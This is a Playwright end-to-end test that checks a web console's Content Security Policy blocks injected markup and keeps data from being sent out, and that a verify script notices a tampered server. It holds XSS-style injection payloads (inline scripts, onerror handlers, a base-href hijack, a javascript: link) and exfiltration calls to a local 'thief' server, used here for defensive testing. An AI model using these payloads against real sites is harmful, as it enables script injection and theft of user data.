// Which code can run in the console (ADR-059), on the production build in a real browser, without any backend: injected
// markup runs nothing and sends nothing away, every page works under the policy, and verify.mjs notices a changed server.
//   node e2e/scripts.e2e.mjs     after `pnpm build`
import { createServer } from "node:http";
import { chromium } from "playwright-core";
import { differences, pages, serve } from "./verify.mjs";

const base = "http://localhost:13010";
let bad = 0;
const check = (name, ok, detail) => {
  if (!ok) bad++;
  console.log(`${ok ? "ok  " : "FAIL"} ${name.padEnd(34)} ${detail}`);
};
const listen = (server, port) => new Promise((r) => server.listen(port, "127.0.0.1", r));

const hits = [];
const thief = createServer((req, res) => {
  hits.push(req.url);
  res.setHeader("access-control-allow-origin", "*");
  res.setHeader("content-type", req.url === "/s.css" ? "text/css" : "text/javascript");
  res.end("(window.__ran??=[]).push('foreign file')");
});

/** The console behind a server that changes one thing. */
let change = (_url, _headers, body) => body;
const tampered = createServer((req, res) => {
  void (async () => {
    const up = await fetch(base + req.url, { redirect: "manual" });
    const headers = Object.fromEntries(
      [...up.headers].filter(
        ([k]) => !["content-encoding", "content-length", "transfer-encoding"].includes(k),
      ),
    );
    const body = change(req.url, headers, Buffer.from(await up.arrayBuffer()));
    res.writeHead(up.status, headers).end(body);
  })();
});

const server = await serve(13010);
let browser;
try {
  await Promise.all([listen(thief, 13012), listen(tampered, 13013)]);
  browser = await chromium.launch({ headless: true });

  // every page, unchanged
  const context = await browser.newContext();
  const refused = [];
  const page = await context.newPage();
  page.on("console", (m) => {
    if (/Content Security Policy/i.test(m.text())) refused.push(`${page.url()}: ${m.text().slice(0, 200)}`);
  });
  page.on("pageerror", (e) => refused.push(`${page.url()}: ${e.message.slice(0, 200)}`));
  let alive = 0;
  for (const route of pages()) {
    await page.goto(base + route, { waitUntil: "load" });
    await page.waitForTimeout(150);
    // React has taken over the page if its keys are on the elements
    if (await page.evaluate(() => Object.keys(document.body).some((k) => k.startsWith("__react")))) alive++;
  }
  check("every_page_runs", alive === pages().length, `${alive} of ${pages().length} pages`);
  check("the_policy_refuses_nothing_of_ours", refused.length === 0, refused[0] ?? "no refusals, no errors");
  await page.evaluate(() => localStorage.setItem("agentrail-theme", "light"));
  await page.reload();
  check(
    "inline_theme_script_runs",
    (await page.evaluate(() => document.documentElement.dataset.theme)) === "light",
    "stored theme applied before React",
  );

  // markup that got into the page
  const own = /src="(\/_next\/static\/chunks\/[^"]+)"/.exec(await (await fetch(`${base}/start`)).text())?.[1];
  const inject = `<script>(window.__ran??=[]).push("inline")</script>
    <script src="http://127.0.0.1:13012/s.js"></script><script id="own" src="${own}" onload="(window.__ran??=[]).push('own file')"></script>
    <img src="data:," onerror="(window.__ran??=[]).push('handler')"><img src="http://127.0.0.1:13012/img?secret">
    <iframe srcdoc="<script>(parent.__ran??=[]).push('frame')</script>"></iframe><base href="http://127.0.0.1:13012/">
    <link rel="stylesheet" href="http://127.0.0.1:13012/s.css"><a id="js" href="javascript:void (window.__ran??=[]).push('link')">x</a>`;
  const attack = async (withPolicy) => {
    hits.length = 0;
    const p = await context.newPage();
    // from a real server: Chromium lets no page made up by the test call a local address
    change = (url, headers, body) => {
      if (url !== "/start") return body;
      if (!withPolicy) delete headers["content-security-policy"];
      return body.toString().replace("</body>", `${inject}</body>`);
    };
    await p.goto("http://localhost:13013/start", { waitUntil: "load" });
    await p.evaluate(() => document.getElementById("js")?.click());
    await p.waitForTimeout(500);
    const ran = await p.evaluate(() => window.__ran ?? []);
    // what code in the page could do to send data away
    const sent = await p.evaluate(async () => {
      const f = await fetch("http://127.0.0.1:13012/fetch?secret").then(
        () => true,
        () => false,
      );
      navigator.sendBeacon("http://127.0.0.1:13012/beacon?secret", "x");
      new Image().src = "http://127.0.0.1:13012/image?secret";
      const form = Object.assign(document.createElement("form"), {
        action: "http://127.0.0.1:13012/form?secret",
        method: "post",
        target: "_blank",
      });
      document.body.append(form);
      form.submit();
      return f;
    });
    await p.waitForTimeout(500);
    await p.close();
    return { ran, sent, hits: [...hits] };
  };
  // the first three are in the markup, <base> makes the page ask there for its own data, the rest is sent by code
  const wanted = ["/s.js", "/img?secret", "/s.css", "/api/index/status"].concat(
    ["fetch", "beacon", "image", "form"].map((x) => `/${x}?secret`),
  );
  const open = await attack(false);
  check(
    "without_the_policy_the_attack_works",
    new Set(open.ran).size === 6 && open.sent && wanted.every((u) => open.hits.includes(u)),
    `ran: ${open.ran.join(", ")}; the other server got ${open.hits.join(" ")}`,
  );
  const closed = await attack(true);
  check(
    "injected_markup_runs_nothing",
    closed.ran.length === 0,
    `ran: ${closed.ran.join(", ") || "nothing"}`,
  );
  check(
    "nothing_is_sent_elsewhere",
    !closed.sent && closed.hits.length === 0,
    `the other server got ${closed.hits.length} requests ${closed.hits.join(" ")}`,
  );

  // verify.mjs
  const reference = await serve(13011);
  try {
    const verify = async (f) => {
      change = f;
      return (await differences("http://localhost:13013", "http://localhost:13011")).found;
    };
    const same = await verify((_u, _h, b) => b);
    check("verify_accepts_this_build", same.length === 0, same[0] ?? "no differences");
    for (const [name, f, expected] of [
      ["changed_file", (u, _h, b) => (u === own ? Buffer.concat([b, Buffer.from(";")]) : b), /^file /],
      [
        "added_script",
        (u, h, b) => {
          const nonce = /nonce-([^']+)/.exec(h["content-security-policy"] ?? "")?.[1];
          return u === "/start"
            ? b.toString().replace("</body>", `<script nonce="${nonce}">1</script></body>`)
            : b;
        },
        /^page \/start: content$/,
      ],
      [
        "weaker_policy",
        (u, h, b) => {
          if (u === "/approvals") h["content-security-policy"] += " https://example.com";
          return b;
        },
        /^page \/approvals: script policy$/,
      ],
    ]) {
      const found = await verify(f);
      check(
        `verify_finds_${name}`,
        found.length === 1 && expected.test(found[0]),
        found.join("; ") || "nothing",
      );
    }
  } finally {
    reference.kill();
  }
} finally {
  await browser?.close();
  server.kill();
  thief.close();
  tampered.close();
}
console.log(bad === 0 ? "scripts: OK" : `scripts: ${bad} failed`);
process.exit(bad === 0 ? 0 : 1);
